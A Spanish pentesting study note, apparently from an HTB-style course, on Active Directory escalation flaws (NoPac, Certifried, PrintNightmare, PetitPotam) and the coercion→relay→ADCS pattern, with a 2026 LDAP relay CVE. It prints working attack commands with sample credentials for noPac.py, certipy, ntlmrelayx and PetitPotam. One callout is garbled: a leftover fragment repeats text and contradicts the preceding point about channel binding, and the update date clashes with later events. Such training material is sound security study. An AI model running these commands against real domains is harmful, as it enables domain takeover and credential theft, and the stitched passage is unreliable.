---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Explotacion
Descripción: "Las vulnerabilidades AD que llevan de un usuario cualquiera a Domain Admin (NoPac, Certifried, PetitPotam) y el patrón durable coacción→relay→ADCS"
Fecha de actualización: 2026-07-21
Nota previa: "[[48 - El problema Double Hop de Kerberos]]"
Nota siguiente: "[[50 - Configuraciones erróneas varias]]"
Area: "[[AD Escalada y movimiento.base|Escalada y movimiento]]"
---

Cada cierto tiempo aparece una vulnerabilidad específica de AD que <mark style="background: #FFB86CA6;">lleva de un usuario cualquiera a Domain Admin en minutos</mark>. HTB cubre tres clásicas de 2021; la clave en 2026 es saber <mark style="background: #FFB8EBA6;">cuáles siguen vivas y cuál es el patrón que perdura</mark>.

# NoPac (CVE-2021-42278 + CVE-2021-42287)

> [!warning]+ Por qué ya casi nunca funciona
> La corrección no arregló la búsqueda de cuentas: **ató el ticket a quien lo pidió** añadiendo el SID del solicitante al PAC del TGT. Desde el **11 de octubre de 2022** el KDC lo exige (`PacRequestorEnforcement`) y un intento fallido deja el evento **38** *Requestor Mismatch*, cuyo propio texto dice que el renombrado "puede haber sido parte de un intento de explotación". El mecanismo, en [[05 - El PAC por dentro]]. Comprueba el nivel de parche **antes** de gastar el intento: fallar aquí es una alerta de alta fidelidad.

*SamAccountName spoofing*: renombras una cuenta de equipo que controlas para suplantar al DC y obtienes un TGS como `SYSTEM` del DC → shell o DCSync directo.

```shell-session
$ noPac.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host DC01 --impersonate administrator -dump
```

Parcheada en noviembre de 2021, pero letal donde no se aplicó.

# Certifried (CVE-2022-26923)

La fusión de sAMAccountName spoofing con ADCS: <mark style="background: #FF5582A6;">un usuario estándar puede crear una cuenta de máquina</mark> (cuota por defecto `ms-DS-MachineAccountQuota=10`), falsificarle el `dNSHostName` para suplantar a un DC, y pedir un certificado de autenticación de máquina cuyo mapeo se resuelve por ese `dNSHostName` falso → certificado utilizable **como el DC** → TGT → DCSync.

```shell-session
$ certipy account update -u user@domain.local -p pass -user 'EVILPC$' -dns-hostname dc01.domain.local
$ certipy req -u 'EVILPC$' -p pass -ca <CA> -template Machine
```

Parcheada en mayo de 2022 (CVSS 8.8), pero sigue viva donde no se aplicó — hoy más habitual que noPac.

# PrintNightmare (CVE-2021-34527, hermana de CVE-2021-1675)

RCE/LPE en el servicio `Print Spooler`. <mark style="background: #FFB8EBA6;">El spooler sigue activo por defecto en muchos servidores</mark> (incluidos DCs mal endurecidos), así que compruébalo aunque el CVE sea viejo.

# PetitPotam y el patrón que perdura

`PetitPotam` (MS-EFSRPC) **coacciona** al DC para que se autentique contra ti. Por sí solo no es nada; combinado, es demoledor:

<mark style="background: #FF5582A6;">coacción → NTLM relay → ADCS</mark>. Fuerzas al DC a autenticarse ([[22 - Coerción de autenticación]]), retransmites esa autenticación ([[23 - NTLM Relay]]) al servicio de inscripción web de `ADCS` (ESC8) y obtienes un **certificado del DC**, que canjeas por un TGT y usas para DCSync.

```shell-session
$ impacket-ntlmrelayx -t http://ca01/certsrv/certfnsh.asp -smb2support --adcs
$ python3 PetitPotam.py <attacker-ip> <dc-ip>
```

> [!info]+ El vector durable de 2026: coerción + relay + ADCS
> **NoPac** y **PrintNightmare** están parcheados por defecto (parche de código) en sistemas actualizados. **PetitPotam no**: el parche de 2021 (`CVE-2021-36942`) solo cerró la invocación **no autenticada**; con cualquier credencial de dominio válida sigue coaccionando hoy — su mitigación real es de **configuración** (EPA en ADCS, SMB signing, restringir NTLM), no un parche que lo neutralice. Y eso es justo lo que no envejece: el patrón **coacción→relay→ADCS**. `Coercer` unifica los métodos de coacción (PetitPotam, PrinterBug, DFSCoerce…) y `Certipy` explota toda la familia de misconfiguraciones ADCS. Un ADCS mal configurado es hoy la vía más limpia a Domain Admin; el catálogo `ESC1`-`ESC16` y su explotación están en el sub-tema [[39 - Primer de ADCS|ADCS]] (en concreto el relay a la web de la CA, [[42 - Escalada por la CA y sus endpoints (ESC6, ESC7, ESC8, ESC11)|ESC8]]), y el uso del certificado en [[17 - Pass the Certificate]].
>
> **Novedad de 2026** que amplía el patrón: `CVE-2026-70229` (CVSS 8.1, publicado el **13 de octubre de 2026**) rompió la creencia de que «con LDAP signing el relay a LDAP muere». El fallo es de **autorización, no de firma**: tras una reautenticación dentro de la sesión, el DC puede verificar la firma bajo una identidad y aplicar el cambio de directorio bajo otra — y así el relay escribe `msDS-AllowedToActOnBehalfOfOtherIdentity` ([[37 - Delegación basada en recursos (RBCD)|RBCD]]) con el signing exigido.
>
> <mark style="background: #FFB8EBA6;">Precisión que casi todo el mundo pasa por alto</mark>: el ataque va sobre **389/TCP en claro**, y ahí el *channel binding* **no aplica en absoluto** — CBT ata la autenticación al canal TLS, así que solo existe en LDAPS (636). Decir «funcionaba con CBT exigido» es incorrecto: no es que lo saltara, es que en 389 no hay canal que atar. De hecho, los análisis señalan que el bypass **falla si se bloquea el 389**, lo que convierte «forzar LDAPS y cerrar el 389 en claro» en la mitigación de configuración más contundente, aparte del parche. Esto reabre el relay directo a LDAP como alternativa a la ruta ADCS. Detalle en [[19 - Detección y evasión de la enumeración LDAP]].|RBCD]]). Ya no basta exigir uno de los dos: hace falta signing + CBT **y** el parche de octubre de 2026. Esto reabre el relay directo a LDAP como alternativa a la ruta ADCS. Detalle en [[19 - Detección y evasión de la enumeración LDAP]].

> [!important]+ `CVE-2026-70229`, con los datos de la fuente autoritativa
> Verificado contra el registro de NVD (publicado 2026-10-13, estado *Analyzed*, enviado por Microsoft como CNA). Tres precisiones que cambian cómo se usa:
>
> **El alcance es mayor de lo que se repite.** Están afectados **Server 2012, 2012 R2, 2016, 2019, 2022 y 2025** — las versiones corregidas son `6.2.9200.26434`, `6.3.9600.23470`, `10.0.14393.9612`, `10.0.17763.9376`, `10.0.20348.5761` y `10.0.26100.33650` respectivamente. <mark style="background: #FFB8EBA6;">La versión del build es lo que hay que comprobar</mark>, no «si está parcheado»: un DC de 2012 R2 por debajo de `6.3.9600.23470` sigue siendo vulnerable.
>
> **No es trivial de explotar.** El vector es `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`, base 8.1. <mark style="background: #FFB86CA6;">La `AC:H` (complejidad alta) es el dato que falta en todos los resúmenes</mark>: no se requieren privilegios ni interacción, pero el ataque depende de condiciones que no controlas del todo. Cuenta con intentos fallidos, no con un disparo seguro. La evaluación SSVC de CISA registra la explotación como «none».
>
> **La clasificación de Microsoft no dice «bypass de firma».** Su descripción es «incorrect authorization in Active Directory Domain Services allows an unauthorized attacker to **execute code over a network**», con `CWE-863` (*Incorrect Authorization*). La descripción del mecanismo —desincronizar la identidad que firma de la que autoriza— viene de la investigación, no del aviso. Las dos son correctas: el fabricante clasifica por **impacto**, la investigación explica el **cómo**. Si lo citas en un informe, usa la del fabricante y la referencia de la investigación aparte.
>
> *(No se pudo confirmar el número de KB: la página de MSRC es JavaScript y no renderiza, su API CVRF excede el límite de descarga, y NVD no incluye referencias a KB. **`KB5126646` circula en fuentes secundarias y queda sin verificar** — usa los números de build de arriba, que sí son del registro, para decidir si un DC está cubierto.)*
> [!info]+ Fuentes de los CVE
> Datos de `CVE-2026-70229` (productos, builds corregidos, CVSS, CWE y estado) tomados del [registro de NVD](https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-70229), cuyo origen es la propia Microsoft como CNA (`secure@microsoft.com`), consultado el 2026-12-26. El aviso de MSRC no se pudo leer por renderizado JavaScript.

> [!warning]+ Comprueba siempre el parche
> Antes de lanzar un exploit *bleeding-edge*, confirma el nivel de parche del objetivo: en un dominio al día son ruido inútil que dispara alertas. Su sitio es el entorno desactualizado —que abundan—. Telemetría en [[66 - Detección y evasión en AD]].
